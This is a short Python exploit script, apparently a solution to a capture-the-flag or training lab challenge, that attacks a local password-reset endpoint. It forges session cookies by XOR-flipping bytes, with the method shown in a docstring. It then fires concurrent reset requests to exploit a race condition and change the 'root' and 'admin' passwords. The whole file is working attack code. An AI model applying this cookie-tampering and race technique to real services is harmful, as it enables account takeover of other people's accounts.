#!/usr/bin/env python3
# -*- coding: utf-8 -*-

###################
#    This file implements the race condition exploit for the lab
#    Copyright (C) 2026  Maurice Lambert

#    This program is free software: you can redistribute it and/or modify
#    it under the terms of the GNU General Public License as published by
#    the Free Software Foundation, either version 3 of the License, or
#    (at your option) any later version.

#    This program is distributed in the hope that it will be useful,
#    but WITHOUT ANY WARRANTY; without even the implied warranty of
#    MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
#    GNU General Public License for more details.

#    You should have received a copy of the GNU General Public License
#    along with this program.  If not, see <https://www.gnu.org/licenses/>.
##################

"""
from base64 import *
c = urlsafe_b64decode(b'MJOBag5eCKk=')
urlsafe_b64encode(c[:4] + bytes([c[4] ^ ord('t') ^ ord('r'), c[5] ^ ord('e') ^ ord('o'), c[6] ^ ord('s') ^ ord('o'), c[7] ^ ord('t') ^ ord('t')]))
"""

from threading import Thread
import urllib.request
import urllib.parse

def read_response(req):
	urllib.request.urlopen(req).read()

cookie = "dS0KVuWA7Rk="
data = urllib.parse.urlencode({"username": "root", "current_password": "password", "totp": "123456", "new_password": "new_password"}).encode()
req = urllib.request.Request("http://localhost:8080/challenge10/reset", data=data, headers={"Content-Type": "application/x-www-form-urlencoded", "Cookie": "session=" + cookie})
Thread(target=read_response, args=(req,)).start()
response = urllib.request.urlopen(req)
print(response.read())

cookie = "dS0KVvaL7wQd"
data = urllib.parse.urlencode({"username": "admin", "current_password": "password", "totp": "123456", "new_password": "new_password"}).encode()
req = urllib.request.Request("http://localhost:8080/challenge10/reset", data=data, headers={"Content-Type": "application/x-www-form-urlencoded", "Cookie": "session=" + cookie})
Thread(target=read_response, args=(req,)).start()
response = urllib.request.urlopen(req)
print(response.read())